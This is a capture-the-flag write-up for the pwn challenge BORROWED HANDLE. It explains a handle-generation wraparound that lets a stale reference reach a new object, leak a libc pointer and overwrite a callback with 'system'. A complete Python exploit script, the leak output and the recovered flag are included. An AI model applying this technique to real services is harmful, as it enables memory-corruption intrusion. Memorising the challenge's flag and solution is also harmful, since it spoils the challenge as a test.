---
title: "BORROWED HANDLE"
ctf: "0xV01D CTF 2026 Qualifiers"
date: 2026-12-31
category: pwn
flag_format: "0xV01D{...}"
author: "0xpoisonous"
team: "mast3rm1nds"
flag: "0xV01D{salt_castle_walks_pale_journal_pours_wash}"
---

# BORROWED HANDLE

**Category:** Pwn  
**Team:** mast3rm1nds · **Author:** 0xpoisonous  
**Flag:** 0xV01D{salt_castle_walks_pale_journal_pours_wash}

## Summary

BORROWED HANDLE is a native service with an 8-slot object table. Every reference keeps its old handle after the object is released. A handle is a slot number plus a 16-bit generation.

When the last reference to an object is released, the generation does not advance by a constant. It advances by the object's length plus one:

~~~text
generation = (generation + obj->len + 1) & 0xffff
~~~

A 1023-byte parcel makes each release add 1024 to the generation. After 64 releases the generation has wrapped all the way back to 0. The old reference then resolves to a new parcel in the same slot. Its callback pointer leaks through `READ`, and `EDIT` can overwrite that callback with `system`.

## Handle and reference layout

The source is in [source/](source/). The relevant types from [source/service.c](source/service.c):

- `handle = ((slot + 1) << 16) | generation`. Slots are 0 through 7 and the generation is 16 bits.
- References are stored in an append-only table. Releasing the last reference frees the object but leaves the reference entry and its old handle in that table.
- There are two FIFO free queues. Strings take even slots (0, 2, 4, 6) and parcels take odd slots (1, 3, 5, 7). A released slot goes to the back of its own queue.
- A parcel starts with a function pointer `cb`, then an 8-byte magic value, then the length and the payload.

When the last reference is released:

~~~c
uint32_t incr = obj_len(type, g_slots[s].ptr) + 1;
g_slots[s].gen = (uint16_t)((g_slots[s].gen + incr) & GEN_MASK);
~~~

The service also has a serial number for each occupant. `READ` only takes the stale-reference branch when the slot's serial is different from the serial saved in the reference. This matters: a live object cannot simply be read as a header. The handle has to resolve again first, which is what the generation wrap gives us.

## Exploit

The full script is [exploit.py](exploit.py). The short version:

1. Create a parcel with a payload of 1023 bytes. It lands in slot 1 and gets handle `0x20000` (generation 0). Save its reference id as `r0`.
2. Create three more parcels. They use the other three parcel slots (3, 5 and 7), so slot 1 will be the only parcel slot available after it is released.
3. Release `r0`. The slot generation becomes 0 + 1023 + 1 = 1024.
4. Repeat 63 times: create another 1023-byte parcel (it goes to slot 1), then release it. Each round adds another 1024. At the end, 64 releases have added 64 × 1024 = 65536, so the low 16 bits of the generation are 0 again.
5. Create one more 1023-byte parcel. Its handle is `0x20000` again. This is a new object with a new serial, so the old reference `r0` now takes the stale path.
6. Send `READ r0`. It hex-dumps the first 16 bytes of the new parcel: the 8-byte callback pointer (initially `puts`) and the magic bytes `BORROWED`.

The leak data looked like this (the pointer changes because of ASLR):

~~~text
DATA: 004abbf2197f0000424f52524f574544
~~~

The first qword is `puts`. From the provided `libc.so.6`, `puts` is at 0x87a00 and `system` is at 0x58780, so:

~~~text
system = puts - 0x2f280
~~~

7. Use `EDIT <wrap-ref> 8 <system as 8 little-endian bytes>`. This overwrites only the parcel's callback pointer; the magic and the payload stay intact.
8. Send `FLUSH <wrap-ref>`. The service calls `cb(g_plat->cmd)`, and the command string is "cat <flag path>". With the callback changed to system, this runs system("cat <flag path>") and the flag comes back before `OK`.

## Solver code

~~~python
import re
import socket
import sys

DELTA = 0x58780 - 0x87a00   # system - puts in the provided libc


def main():
    host = sys.argv[1]
    port = int(sys.argv[2])
    s = socket.create_connection((host, port), timeout=15)
    f = s.makefile("rwb", buffering=0)

    def rl():
        line = f.readline()
        if not line:
            raise EOFError("connection closed")
        return line.decode("latin1").rstrip("\r\n")

    while True:
        if rl() == "READY":
            break

    def cmd(c):
        f.write((c + "\n").encode())
        return rl()

    big = "41" * 1023
    rep = cmd("PARCEL " + big)
    assert "h=0x20000" in rep
    r0 = int(re.search(r"r=(\d+)", rep).group(1))

    for _ in range(3):
        cmd("PARCEL")

    assert cmd("REL %d" % r0) == "OK"
    for i in range(1, 64):
        rep = cmd("PARCEL " + big)
        m = re.search(r"OK r=(\d+) h=(0x[0-9a-f]+)", rep)
        assert m, rep
        rid = int(m.group(1))
        h = int(m.group(2), 16)
        assert (h >> 16) - 1 == 1
        assert (h & 0xFFFF) == ((i * 1024) & 0xFFFF)
        assert cmd("REL %d" % rid) == "OK"

    rep = cmd("PARCEL " + big)
    m = re.search(r"OK r=(\d+) h=(0x[0-9a-f]+)", rep)
    assert m and int(m.group(2), 16) == 0x20000
    wr = int(m.group(1))

    rep = cmd("READ %d" % r0)
    data = bytes.fromhex(re.fullmatch(r"DATA: ([0-9a-f]+)", rep).group(1))
    puts = int.from_bytes(data[:8], "little")
    assert data[8:16] == b"BORROWED"
    system = (puts + DELTA) & 0xFFFFFFFFFFFFFFFF
    print("puts leak:", hex(puts), "system:", hex(system))

    assert cmd("EDIT %d 8 %s" % (wr, system.to_bytes(8, "little").hex())) == "OK"

    f.write(("FLUSH %d\n" % wr).encode())
    out = []
    while True:
        line = rl()
        out.append(line)
        if line == "OK":
            break
    text = "\n".join(out)
    print(text)
~~~


Run it against the instance endpoint:

~~~bash
python exploit.py HOST PORT
~~~

The callback output contained:

~~~text
0xV01D{salt_castle_walks_pale_journal_pours_wash}
~~~

The server also prints `OK` after the callback line, since FLUSH always follows the callback with its own reply.

## Notes

The challenge text mentions a second flaw: a JNI-style UTF copy is kept after release in `g_utf`. I did not need that path. The stale parcel reference explained above was enough to leak `puts` and overwrite the callback.

One submission detail: the metadata suggested adding the instance suffix to the recovered key. The platform rejected that suffix. The raw `cat` output was accepted at 14:58:58Z, so the flag is the one printed above.
